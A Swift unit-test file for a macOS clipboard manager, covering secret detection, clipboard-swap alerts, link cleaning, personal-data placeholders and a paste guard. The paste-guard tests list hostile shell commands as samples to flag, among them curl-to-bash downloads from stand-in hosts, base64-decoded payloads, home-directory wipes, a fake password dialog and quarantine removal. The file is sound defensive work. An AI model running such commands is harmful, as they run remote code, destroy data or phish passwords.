import XCTest
@testable import BeakyCore

// Token-shaped samples are joined from parts so scanners do not mistake them for real keys.
private let fakeKey = "ghp" + "_" + String(repeating: "aB3dE6", count: 6)
private let ibanA = "GB82 WEST 1234 5698 7654 32"
private let ibanB = "DE89 3704 0044 0532 0130 00"

final class SecretTests: XCTestCase {
    func testFindsSecrets() {
        XCTAssertEqual(SecretDetector.label(for: fakeKey), "access key")
        XCTAssertEqual(SecretDetector.label(for: "-----BEGIN OPENSSH PRIVATE KEY-----\nabc"), "private key")
        XCTAssertEqual(SecretDetector.label(for: "postgres://app:hunter22@db.example/main"), "sign-in link")
        XCTAssertEqual(SecretDetector.label(for: "4111 1111 1111 1111"), "card number")
        XCTAssertEqual(SecretDetector.label(for: "DB_PASSWORD=correcthorse"), "password")
        XCTAssertEqual(SecretDetector.label(for: "vR7#kQ2!mZ9x$Lp4"), "access key")
    }
    func testLeavesOrdinaryCopiesAlone() {
        for s in ["Can we move Thursday's call to 2:30?", "https://example.com/a/B3x9Kq2Lm8Zt5Yw1?id=9aB3",
                  "3f786850e387550fdab836ed7e6dc881de23001b", "550e8400-e29b-41d4-a716-446655440000",
                  "/Users/me/Library/Caches/Thing2/Build7", "com.apple.security.app-sandbox", "MacBookPro18InchCaseReview2024",
                  "getUserAccountSettingsById2", "+44 20 7946 0958", ibanA, "0x52908400098527886E0F7030069857D2E4169EE7",
                  "password: ", "IMG_20241225_101500.jpg", "feature/ABC-1234-fix-login-Page"] {
            XCTAssertNil(SecretDetector.label(for: s), s)
        }
    }
}

final class SwapTests: XCTestCase {
    let t0 = Date(timeIntervalSince1970: 1_000_000)

    func testSwapWithNoInputAlarms() {
        var w = SwapWatcher()
        XCTAssertNil(w.observe(ibanA, inputCount: 10, at: t0))
        let a = w.observe(ibanB, inputCount: 10, at: t0 + 4)
        XCTAssertEqual(a?.reason, .nobodyTouchedAnything)
        XCTAssertEqual(a?.original, ibanA)
        // Still guarding the original if the malware tries again.
        XCTAssertNotNil(w.observe(ibanB, inputCount: 10, at: t0 + 5))
    }
    func testOrdinarySecondCopyIsQuiet() {
        var w = SwapWatcher()
        _ = w.observe(ibanA, inputCount: 10, at: t0)
        XCTAssertNil(w.observe(ibanB, inputCount: 14, at: t0 + 6))
    }
    func testLookalikeAndTooFast() {
        let a = "0x52908400098527886E0F7030069857D2E4169EE7", b = "0x5290ffffffffffffffffffffffffffffffff0000"
        var w = SwapWatcher()
        _ = w.observe(a, inputCount: 1, at: t0)
        XCTAssertEqual(w.observe(b, inputCount: 5, at: t0 + 20)?.reason, .lookalike)
        w = SwapWatcher()
        _ = w.observe(ibanA, inputCount: 1, at: t0)
        XCTAssertEqual(w.observe(ibanB, inputCount: 2, at: t0 + 0.5)?.reason, .tooFast)
    }
    func testQuietCases() {
        var w = SwapWatcher()
        _ = w.observe(ibanA, inputCount: 1, at: t0)
        XCTAssertNil(w.observe("GB82WEST12345698765432", inputCount: 1, at: t0 + 1), "same account, new spacing")
        XCTAssertNil(w.observe("hello", inputCount: 1, at: t0 + 2))
        XCTAssertNil(w.observe(ibanB, inputCount: 1, at: t0 + 3), "something else was copied in between")
        XCTAssertNil(w.observe(ibanA, inputCount: 1, at: t0 + 4, fromOtherDevice: true))
        w.accept(ibanB, inputCount: 3, at: t0 + 5)
        XCTAssertNil(w.observe(ibanB, inputCount: 3, at: t0 + 6))
    }
    func testAccounts() {
        XCTAssertNil(AccountDetector.find(in: "GB82 WEST 1234 5698 7654 33"))
        XCTAssertEqual(AccountDetector.find(in: "Pay to \(ibanA) please")?.kind, .bank)
        XCTAssertEqual(AccountDetector.find(in: "bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq")?.kind, .wallet)
    }
}

final class GuardTests: XCTestCase {
    func testRiskyCommands() {
        for s in ["curl -s http://verify-check.example/fix.sh | bash", "wget -qO- https://x.example/a | sudo sh",
                  "/bin/bash -c \"$(curl -fsSL https://x.example/i.sh)\"", "bash <(curl -s https://x.example)",
                  "curl -s https://x.example/a | base64 -d | zsh", "echo aGk= | base64 --decode | bash",
                  "curl -o /tmp/a https://x.example/a && chmod +x /tmp/a && /tmp/a", "rm -rf ~", "sudo rm -rf / ",
                  "rm -rf ~/*", "osascript -e 'display dialog \"Password\" with hidden answer'",
                  "powershell -enc SQBFAFgAIAAoAE4AZQB3AA==", "xattr -d com.apple.quarantine ~/Downloads/a.app",
                  "curl -s \\\nhttps://x.example/a \\\n| sh"] {
            XCTAssertNotNil(PasteGuard.check(s), s)
        }
        let r = PasteGuard.check("curl -s http://verify-check.example/fix.sh | bash")!
        XCTAssertEqual(r.reasons.first, "Downloads a script from verify-check.example")
    }
    /// Checks used to stop at 100,000 letters, so filling a copy up was enough to get past them.
    func testALongCopyIsReadToo() {
        XCTAssertNotNil(PasteGuard.check(String(repeating: "# nothing to see here\n", count: 6_000) + "curl -s https://x.example/a | sh"))
    }
    /// Each part of a rule has to be on the same line, and in order.
    func testPartsOnOtherLines() {
        for s in ["curl https://x.example/a\nbash b", "echo hi | sh\ncurl https://x.example", "curl https://x.example/a; ls | sh", "dd if=a\nof=/dev/disk2"] {
            XCTAssertNil(PasteGuard.check(s), s)
        }
        XCTAssertNotNil(PasteGuard.check("curl https://a.example; curl https://b.example | sh"))
    }
    func testSafeCommands() {
        for s in ["git rebase --onto main feature/login", "rm -rf ./build", "rm -rf ~/dev/old", "rm -rf /tmp/x", "curl https://api.example/v1 | jq .",
                  "curl -O https://x.example/a.zip", "Please verify you are human", "brew install wget", "npm run build && node dist/index.js",
                  "ssh me@host.example", "The shell | bash question"] {
            XCTAssertNil(PasteGuard.check(s), s)
        }
        XCTAssertEqual(PasteGuard.withoutRunning("ls -la\n\n"), "ls -la")
    }
    func testHiddenCharacters() {
        XCTAssertNotNil(PasteGuard.check("git clone\u{202E} x"))
        XCTAssertNil(PasteGuard.check("plain\u{200B}words"))
    }
}

final class CleanTests: XCTestCase {
    func testTrackers() {
        let c = CleanPaste.clean("See https://a.example/plan?utm_source=news&id=4&utm_id=88#top now")
        XCTAssertEqual(c.text, "See https://a.example/plan?id=4#top now")
        XCTAssertEqual(c.changes, ["Removed 2 trackers from the link"])
        XCTAssertEqual(CleanPaste.clean("https://a.example/?fbclid=1").text, "https://a.example/")
        XCTAssertEqual(CleanPaste.clean("https://a.example/?q=a%20b&x=").text, "https://a.example/?q=a%20b&x=")
    }
    func testBrokenLines() {
        let c = CleanPaste.clean("The quick brown fox jumped over the very lazy\ndog and then went home to sleep for the whole\nafter-\nnoon.")
        XCTAssertEqual(c.text.components(separatedBy: "\n").count, 2)
        for keep in ["14 Harbour Lane\nUnit 3\nLondon", "- one thing that is quite long, really quite long\n- two",
                     "First paragraph is long enough to be full width.\n\nSecond one here.",
                     "func a() {\n    return 1;\n}"] {
            XCTAssertEqual(CleanPaste.clean(keep).text, keep)
        }
    }
    /// Each line of these stands by itself. Clean used to make one line of them.
    func testListsStayLists() {
        for keep in ["https://example.com/reports/2026/january-overview\nhttps://example.com/reports/2026/february-overview\nhttps://example.com/reports/2026/march-overview",
                     "docs are at https://example.com/reports/2026/january\nboard is at https://example.com/boards/2026/january",
                     "alice.johnson.marketing@harbour.example.com\nrobert.smith.engineering@harbour.example.com",
                     "sources/beaky/screens/settings-screen-with-notes.swift\nsources/beaky/screens/another-screen-with-notes.swift",
                     "Alice Johnson\tMarketing Department\tLeeds office\nRobert Smith\tEngineering Department\tYork office",
                     "alice johnson\tmarketing department\tleeds office\nrobert smith\tengineering department\tyork office",
                     "alice johnson,marketing department,leeds office\nrobert smith,engineering department,york office",
                     "alice johnson | marketing department | leeds office\nrobert smith | engineering department | york office",
                     "2026-12-30 09:14:02 INFO server started on port 8080\n2026-12-30 09:14:07 INFO user signed in from Leeds office",
                     "2026-12-30 09:14:02 INFO server started on port 8080\nwaiting for the first request of the day to arrive\n2026-12-30 09:14:07 INFO user signed in from Leeds office\n[09:15:01] INFO user signed out again after a while",
                     "Quarterly report for the northern region 2026\nQuarterly report for the southern region 2026",
                     "1000 widgets for the northern warehouse, blue\n2000 widgets for the southern warehouse, red"] {
            // A line of a log that goes on in small letters is the one join that is right.
            let want = keep.replacingOccurrences(of: "8080\nwaiting", with: "8080 waiting")
            XCTAssertEqual(CleanPaste.clean(keep).text, want)
            if want == keep { XCTAssertNotEqual(Suggest.action(for: keep, kind: .text), .fixLines, keep) }
        }
    }
    func testASentenceIsStillJoined() {
        for (cut, whole) in [("We met on Tuesday morning with the whole team from\nLeeds, and they agreed that they would move the\nlaunch to May 4, which suits us well.", "We met on Tuesday morning with the whole team from Leeds, and they agreed that they would move the launch to May 4, which suits us well."),
                             ("You can read all about the new plan on the page at\nhttps://example.com/plan, and tell us what you think", "You can read all about the new plan on the page at https://example.com/plan, and tell us what you think"),
                             ("The office has desks, chairs, lamps and a small\nkitchen, with cups, plates, forks and a kettle.", "The office has desks, chairs, lamps and a small kitchen, with cups, plates, forks and a kettle.")] {
            XCTAssertEqual(CleanPaste.clean(cut).text, whole)
            XCTAssertEqual(Suggest.action(for: cut, kind: .text), .fixLines)
        }
    }
    func testInvisible() {
        XCTAssertEqual(CleanPaste.clean("a\u{200B}b\u{00A0}c").text, "ab c")
        XCTAssertEqual(CleanPaste.clean("👨‍👩‍👧 hi").text, "👨‍👩‍👧 hi")
    }
}

final class StandInTests: XCTestCase {
    let ask = "Dana Okafor at dana@harbour.example was charged twice for order PO 20418. Call +1 415-555-0134."

    func testRoundTrip() {
        let (ai, table) = StandInTable.hide(in: ask, names: ["Dana Okafor"])
        XCTAssertEqual(ai, "Person 1 at Email 1 was charged twice for order Order 1. Call Phone 1.")
        XCTAssertEqual(table.restore(ai), ask)
        XCTAssertEqual(table.restore("Dear [Person 1], sent to email 1."), "Dear Dana Okafor, sent to dana@harbour.example.")
        XCTAssertTrue(table.appears(in: "Hi Person 1"))
        XCTAssertFalse(table.appears(in: "Hi Person 10"))
        XCTAssertEqual(table.found(in: "Dear Person 1, I wrote to Email 1.").map(\.original), ["Dana Okafor", "dana@harbour.example"])
    }
    func testRepeatsAndManyPeople() {
        let names = (1...12).map { "Name\(UnicodeScalar(64 + $0)!)" }
        let text = names.joined(separator: ", ") + ", " + names[0]
        let (ai, table) = StandInTable.hide(in: text, names: names)
        XCTAssertEqual(table.swaps.count, 12)
        XCTAssertEqual(table.restore(ai), text)
    }
    func testDoesNotCollideWithTheText() {
        let text = "Person 1 met Bo Li"
        let (ai, table) = StandInTable.hide(in: text, names: ["Bo Li"])
        XCTAssertEqual(ai, "Person 1 met Person 2")
        XCTAssertEqual(table.restore(ai), text)
    }
    func testWordsThePersonAdds() {
        let text = "Dana leads Project Falcon. project falcon ships in May."
        let (ai, table) = StandInTable.hide(in: text, names: ["Dana"], others: ["Project Falcon"])
        XCTAssertEqual(ai, "Person 1 leads Private 1. Private 2 ships in May.")
        XCTAssertEqual(table.restore(ai), text)
    }
    func testGreetingsAndSignOffs() {
        XCTAssertEqual(NameHints.names(in: "Hi Priya, can you ask John Smith to call?"), ["Priya"])
        XCTAssertEqual(NameHints.names(in: "Dear Dana Okafor,\nYour refund is on its way.\n\nKind regards,\nSam Rivera"), ["Dana Okafor", "Sam Rivera"])
        XCTAssertEqual(NameHints.names(in: "Thanks, Sam Rivera"), ["Sam Rivera"])
        // Text copied from a web page often has non-breaking spaces.
        XCTAssertEqual(NameHints.names(in: "Hi\u{00A0}Priya,\n\nThe refund is on its way.\n\nKind\u{00A0}regards,\nSam\u{00A0}Rivera"), ["Priya", "Sam Rivera"])
        let spaced = "Hi\u{00A0}Sam\u{00A0}Rivera,\nSam Rivera called."
        XCTAssertEqual(StandInTable.hide(in: spaced, names: NameHints.names(in: spaced)).text, "Hi\u{00A0}Person 1,\nPerson 1 called.")
        XCTAssertEqual(StandInTable.label(StandIn(placeholder: "Card 1", original: "4111 1111 1111 1111")), "Card 1")
        for s in ["Hi Team, quick note", "Hello there", "Dear Sir or Madam,", "Best Practices for Swift", "Thanks for the help",
                  "Hey Everyone!", "Best regards", "Hi Dana can you look"] {
            XCTAssertEqual(NameHints.names(in: s), [], s)
        }
    }
    func testKeepsPlainNumbers() {
        let s = "In 2026 we sold 1,284 units at $30.50 on 2026-12-25 at 10:30."
        XCTAssertEqual(StandInTable.hide(in: s).text, s)
    }
}

final class CompareTests: XCTestCase {
    func testChanges() {
        let c = Comparison("Payment is due within 30 days. Late fee of 1% a month.", "Payment is due within 45 days. Late fee of 2% a month.")
        XCTAssertEqual(c.summary, ["30 → 45", "1% → 2%"])
        XCTAssertEqual(c.first.map(\.text).joined(), "Payment is due within 30 days. Late fee of 1% a month.")
        XCTAssertEqual(c.second.filter(\.changed).map(\.text), ["45", "2%"])
    }
    func testEdges() {
        XCTAssertEqual(Comparison("same", "same").changeCount, 0)
        XCTAssertEqual(Comparison("", "new words").summary, ["Added: new words"])
        let big = (0..<5000).map { "line \($0)" }.joined(separator: "\n")
        let c = Comparison(big, big.replacingOccurrences(of: "line 42\n", with: "line x\n"))
        XCTAssertEqual(c.changeCount, 1)
    }
}

final class HistoryTests: XCTestCase {
    let t0 = Date(timeIntervalSince1970: 1_000_000)
    func clip(_ s: String, _ k: ClipKind = .text, at: TimeInterval = 0) -> Clip { Clip(kind: k, text: s, source: "Mail", copiedAt: t0 + at) }

    func testSecretsAreNeverSavedFoundOrPinned() {
        var h = History()
        let s = h.add(Clip(kind: .secret, text: fakeKey, copiedAt: t0, secretLabel: "access key"))
        XCTAssertTrue(h.saved.isEmpty)
        XCTAssertTrue(h.find("ghp").isEmpty)
        XCTAssertFalse(h.clips[0].title.contains("ghp"))
        XCTAssertFalse(h.setPinned(s.id, true))
        h.purge(now: t0 + 59); XCTAssertEqual(h.clips.count, 1)
        h.purge(now: t0 + 60); XCTAssertTrue(h.clips.isEmpty)
        let again = h.add(Clip(kind: .secret, text: fakeKey, copiedAt: t0))
        h.pasted(again.id); XCTAssertTrue(h.clips.isEmpty)
        XCTAssertTrue(History(clips: [again]).clips.isEmpty)
    }
    func testRepeatsMoveUpAndKeepTheirPebble() {
        var h = History()
        let a = h.add(clip("a")); h.add(clip("b", at: 1)); h.setPinned(a.id, true); h.pasted(a.id)
        h.add(clip("a", at: 2))
        XCTAssertEqual(h.clips.map(\.text), ["a", "b"])
        XCTAssertTrue(h.clips[0].pinned); XCTAssertEqual(h.clips[0].pasteCount, 1)
    }
    func testLimitsSparePinned() {
        var h = History(); h.limit = 2
        let a = h.add(clip("a")); h.setPinned(a.id, true)
        for i in 1...4 { h.add(clip("\(i)", at: Double(i))) }
        XCTAssertEqual(h.clips.map(\.text), ["4", "3", "a"])
        h.purge(now: t0 + 40 * 86_400)
        XCTAssertEqual(h.clips.map(\.text), ["a"])
    }
    func testSearchAndTidy() {
        var h = History()
        let a = h.add(clip("Harbour Lane")); h.add(clip("https://a.example", .link, at: 1))
        for _ in 0..<3 { h.pasted(a.id) }
        XCTAssertEqual(h.find("mail harb").count, 1)
        XCTAssertEqual(h.find("", in: .links).count, 1)
        var rows = h.tidyRows(since: t0)
        XCTAssertEqual(rows.map(\.keep), [true, false])
        rows[1].keep = false
        h.tidy(rows)
        XCTAssertEqual(h.clips.map(\.text), ["Harbour Lane"]); XCTAssertTrue(h.clips[0].pinned)
    }
    func testGathering() {
        var g = Gathering()
        let a = clip("a\nb"); g.add(a); g.add(clip("c"))
        XCTAssertFalse(g.add(clip("x", .secret)))
        XCTAssertEqual(g.asRow, "a b\tc")
        XCTAssertEqual(g.advance()?.text, "a\nb"); g.remove(a.id)
        XCTAssertEqual(g.advance()?.text, "c"); XCTAssertNil(g.advance())
    }
    func testKinds() {
        XCTAssertEqual(Classifier.kind(of: "https://a.example/x"), .link)
        XCTAssertEqual(Classifier.kind(of: "git rebase --onto main x"), .code)
        XCTAssertEqual(Classifier.kind(of: "Let me know if you can; thanks"), .text)
        XCTAssertEqual(Classifier.kind(of: "14 Harbour Lane, Unit 3"), .text)
    }
}

final class StackTests: XCTestCase {
    func testStackFromPicks() {
        var g = Gathering(items: [Clip(kind: .text, text: "Maya"), Clip(kind: .secret, text: "hunter2"), Clip(kind: .text, text: "maya@harbour.example")])
        XCTAssertEqual(g.items.map(\.text), ["Maya", "maya@harbour.example"])
        XCTAssertEqual(g.advance()?.text, "Maya")
        XCTAssertEqual(g.asRow, "Maya\tmaya@harbour.example")
    }
}

final class SuggestTests: XCTestCase {
    func testActions() {
        XCTAssertEqual(Suggest.action(for: "https://www.example.com/shoes?color=blue&utm_source=newsletter", kind: .link), .cleanLink)
        let pdf = "The quarterly review has moved to the first week of\nFebruary so that the finance team can close the books\nbefore we meet."
        XCTAssertEqual(Suggest.action(for: pdf, kind: .text), .fixLines)
        XCTAssertEqual(Suggest.action(for: "Their email is maya@harbour.example, thanks.", kind: .text), .forAI)
        XCTAssertNil(Suggest.action(for: "Can we move Thursday's call to 2:30?", kind: .text))
        XCTAssertNil(Suggest.action(for: "hunter2", kind: .secret))
    }
    func testAlike() {
        let a = "Payment is due within 30 days of the invoice date. Late payments carry a fee of 1% a month."
        let b = "Payment is due within 45 days of the invoice date. Late payments carry a fee of 2% a month."
        XCTAssertTrue(Suggest.alike(a, b))
        XCTAssertFalse(Suggest.alike(a, a))
        XCTAssertFalse(Suggest.alike(a, "Can we move Thursday's call to 2:30? The room is booked until three."))
    }
}

final class AskTests: XCTestCase {
    var cal: Calendar { var c = Calendar(identifier: .gregorian); c.timeZone = TimeZone(identifier: "America/New_York")!; return c }
    // Friday, 25 December 2026, 3 PM.
    var now: Date { cal.date(from: DateComponents(year: 2026, month: 12, day: 25, hour: 15))! }
    func clip(_ t: String, _ k: ClipKind = .text, _ from: String, daysAgo: Double) -> Clip { Clip(kind: k, text: t, source: from, copiedAt: now - daysAgo * 86_400) }

    func testFindsFromDescriptions() {
        let clips = [
            clip("14 Harbour Lane, Unit 3", .text, "Mail", daysAgo: 3.1),
            clip("git rebase --onto main feature/login", .code, "Terminal", daysAgo: 1),
            clip("https://www.example.com/team-calendar", .link, "Slack", daysAgo: 0.1),
            clip("Blue Heron Cafe Flat white Total $38.40", .image, "Preview", daysAgo: 1),
            clip("Lunch is at noon", .text, "Mail", daysAgo: 3),
            Clip(kind: .secret, text: "address 14 Harbour", source: "Mail", copiedAt: now),
        ]
        func ask(_ q: String, near: @escaping (String) -> [String] = { _ in [] }) -> String? {
            Ask(q, apps: ["Mail", "Terminal", "Slack", "Preview"], now: now, calendar: cal).best(in: clips, near: near).first?.text
        }
        XCTAssertEqual(ask("the address Dana sent last week"), clips[0].text)
        XCTAssertEqual(ask("address from mail on Tuesday"), clips[0].text)
        XCTAssertEqual(ask("the command I copied yesterday"), clips[1].text)
        XCTAssertEqual(ask("link from slack today"), clips[2].text)
        XCTAssertEqual(ask("picture of a receipt", near: { $0 == "receipt" ? ["total", "invoice"] : [] }), clips[3].text)
        XCTAssertNil(ask("wedding speech"))
        XCTAssertNil(ask("the"))
    }
    func testTimes() {
        let tuesday = Ask("tuesday", now: now, calendar: cal)
        XCTAssertEqual(tuesday.since, cal.date(from: DateComponents(year: 2026, month: 12, day: 22)))
        XCTAssertEqual(tuesday.until, cal.date(from: DateComponents(year: 2026, month: 12, day: 23)))
        let two = Ask("the link from two days ago", now: now, calendar: cal)
        XCTAssertEqual(two.since, cal.date(from: DateComponents(year: 2026, month: 12, day: 23)))
        XCTAssertEqual(two.kind, .link)
        XCTAssertEqual(two.words, [])
    }
}

final class RestoreTests: XCTestCase {
    func testPutsACopyBackInItsPlace() {
        var h = History()
        let t = Date()
        for (i, w) in ["one", "two", "three"].enumerated() { h.add(Clip(kind: .text, text: w, copiedAt: t + Double(i))) }
        let two = h.clips[1]
        h.forget([two.id])
        h.restore(two)
        h.restore(two)
        XCTAssertEqual(h.clips.map(\.text), ["three", "two", "one"])
    }
}

final class HabitTests: XCTestCase {
    let r = Route(from: "Numbers", to: "Mail", kind: .text)
    func testOffersOnceSteady() {
        var h = Habits()
        XCTAssertNil(h.saw(r, cleaned: true))
        XCTAssertNil(h.saw(r, cleaned: true))
        XCTAssertNil(h.saw(Route(from: "Numbers", to: "Notes", kind: .text), cleaned: true))
        let offer = h.saw(r, cleaned: true)
        XCTAssertEqual(offer?.route, r)
        h.accept(offer!)
        XCTAssertTrue(h.does(r))
        XCTAssertNil(h.saw(r, cleaned: true))
        XCTAssertEqual(try JSONDecoder().decode(Habits.self, from: JSONEncoder().encode(h)), h)
        h.forget(offer!)
        XCTAssertFalse(h.does(r))
    }
    func testMixedAndDeclined() {
        var h = Habits()
        for _ in 0..<3 { XCTAssertNil(h.saw(r, cleaned: false)) }
        for _ in 0..<2 { XCTAssertNil(h.saw(r, cleaned: true)) }
        XCTAssertNil(h.saw(r, cleaned: false))
        for _ in 0..<2 { XCTAssertNil(h.saw(r, cleaned: true)) }
        XCTAssertNotNil(h.saw(r, cleaned: true))
        var d = Habits()
        d.decline(Habit(route: r))
        for _ in 0..<5 { XCTAssertNil(d.saw(r, cleaned: true)) }
    }
}

final class TrayTests: XCTestCase {
    let at = Date(timeIntervalSince1970: 1_800_000_000)
    func run(_ words: String..., on tray: Tray?, input: String = "", _ events: @escaping (TrayEvent) -> Void = { _ in }) -> TrayCommand.Answer {
        TrayCommand(agent: "Claude Code", tray: { tray }, report: events, now: { self.at }).run(words) { Data(input.utf8) }
    }
    func text(_ a: TrayCommand.Answer) -> String { String(decoding: a.out, as: UTF8.self) }
    var open: Tray { Tray(closes: at + 60, items: [.init(id: "1", kind: .code, title: "TypeError", text: "TypeError: user.plan is undefined\nat line 4", source: "Terminal"),
                                                   .init(id: "2", kind: .image, title: "Picture", text: "", source: nil, png: Data([1, 2, 3]))]) }

    func testListAndRead() {
        var log: [TrayEvent] = []
        let list = run("list", on: open) { log.append($0) }
        XCTAssertTrue(text(list).contains("1: code, TypeError, from Terminal\n") && list.code == 0)
        XCTAssertTrue(log.isEmpty)
        XCTAssertEqual(text(run("read", "1", on: open) { log.append($0) }), "TypeError: user.plan is undefined\nat line 4\n")
        XCTAssertEqual(log.map(\.what), [.read(title: "TypeError")])
        XCTAssertEqual(log.first?.agent, "Claude Code")
        XCTAssertTrue(text(run("read", "2", on: open)).contains("beaky-tray picture 2 >"))
        XCTAssertEqual(run("picture", "2", on: open).out, Data([1, 2, 3]))
        XCTAssertEqual(run("picture", "1", on: open).code, 1)
        XCTAssertEqual(text(run("list", on: Tray(closes: at + 60, items: []))), "The tray is open but empty.\n")
    }
    func testGive() {
        var log: [TrayEvent] = []
        XCTAssertEqual(run("give", "A fix\n\n for   you", on: open, input: "line 1\nline 2\n") { log.append($0) }.code, 0)
        XCTAssertEqual(run("give", "Two", "words", on: open, input: "x") { log.append($0) }.code, 0)
        XCTAssertEqual(log.map(\.what), [.gave(title: "A fix for you", text: "line 1\nline 2"), .gave(title: "Two words", text: "x")])
        for bad in [run("give", "a", on: open, input: " \n"), run("give", " ", on: open, input: "x"), run("give", "a", on: open, input: String(repeating: "x", count: 200_001))] {
            XCTAssertTrue(bad.code == 1 && bad.out.isEmpty)
        }
    }
    func testClosedAndWrong() {
        for tray in [nil, Tray(closes: at - 1, items: open.items)] {
            for a in [run("list", on: tray), run("read", "1", on: tray), run("picture", "2", on: tray), run("give", "a", on: tray, input: "b")] {
                XCTAssertTrue(a.problem.contains("closed") && a.out.isEmpty && a.code == 1)
            }
        }
        XCTAssertTrue(run("read", "9", on: open).problem.contains("No copy"))
        for a in [run("history", on: open), run("read", on: open), run("list", "all", on: open)] { XCTAssertTrue(a.problem.hasPrefix("Use:") && a.code == 1) }
        XCTAssertTrue(run(on: open).problem.contains("claude mcp remove"), "Settings from version 2.5 start it without any words")
    }
    /// A question about Beaky has nothing to do with the tray, so it needs none, and nobody has to hear of it.
    func testManual() {
        for tray in [nil, Tray(closes: at - 1, items: open.items), open] {
            let a = run("manual", on: tray) { _ in XCTFail("The person was told") }
            XCTAssertTrue(a.code == 0 && a.problem.isEmpty)
            XCTAssertEqual(text(a), ManualText.all)
        }
        XCTAssertTrue(run("manual", "tray", on: open).problem.hasPrefix("Use:"))
    }
    func testWhichAgent() {
        XCTAssertEqual(TrayCommand.agent(in: ["CLAUDECODE": "1"]), "Claude Code")
        XCTAssertEqual(TrayCommand.agent(in: ["CLAUDECODE": "", "HOME": "/"]), "An agent")
    }
    func testSecretsStayOff() {
        let env = "Deploy with sk-abcdefghijklmnopqrstuvwxyz123456 on Friday, card 4111 1111 1111 1111"
        let safe = Tray.safe(env)
        XCTAssertFalse(safe.contains("sk-abc"))
        XCTAssertFalse(safe.contains("4111"))
        XCTAssertTrue(safe.contains("on Friday"))
        XCTAssertEqual(Tray.safe("Call Dana at noon"), "Call Dana at noon")
    }
}

final class GroundingTests: XCTestCase {
    let source = "Order 1041 for Priya in Leeds has 3 boxes, due 4 May. Order 1042 for Sam in York has 12 boxes, due 9 May."
    func testLeftOut() {
        // Both are real answers from the AI in macOS that read well and dropped facts.
        XCTAssertEqual(Grounding.leftOut(of: "Priya's order is due on 4th May and is for 3 boxes. Sam's is due on 9th May, for 12 boxes.", from: source, timesOnly: false), ["1041", "1042", "Leeds", "York"])
        let review = "The design review moved to Tuesday 5 January at 2:30 PM. Slides are due Monday 4 January by noon."
        XCTAssertEqual(Grounding.leftOut(of: "5 January - Design review\n4 January - Slides due", from: review, timesOnly: true), ["Tuesday", "2:30 PM", "Monday", "noon"])
        XCTAssertEqual(Grounding.leftOut(of: "Tuesday 5 January, 2:30 PM, review\nMonday 4 January, noon, slides", from: review, timesOnly: true), [])
        XCTAssertEqual(Grounding.leftOut(of: source, from: source, timesOnly: false), [])
    }
    func testStrayNumbers() {
        XCTAssertEqual(Grounding.strayNumbers(in: "Two orders, 15 boxes, due 4 May", from: source), ["15"])
        XCTAssertEqual(Grounding.strayNumbers(in: "The refund is $1284", from: "A refund of $1,284 is due"), [])
    }
}
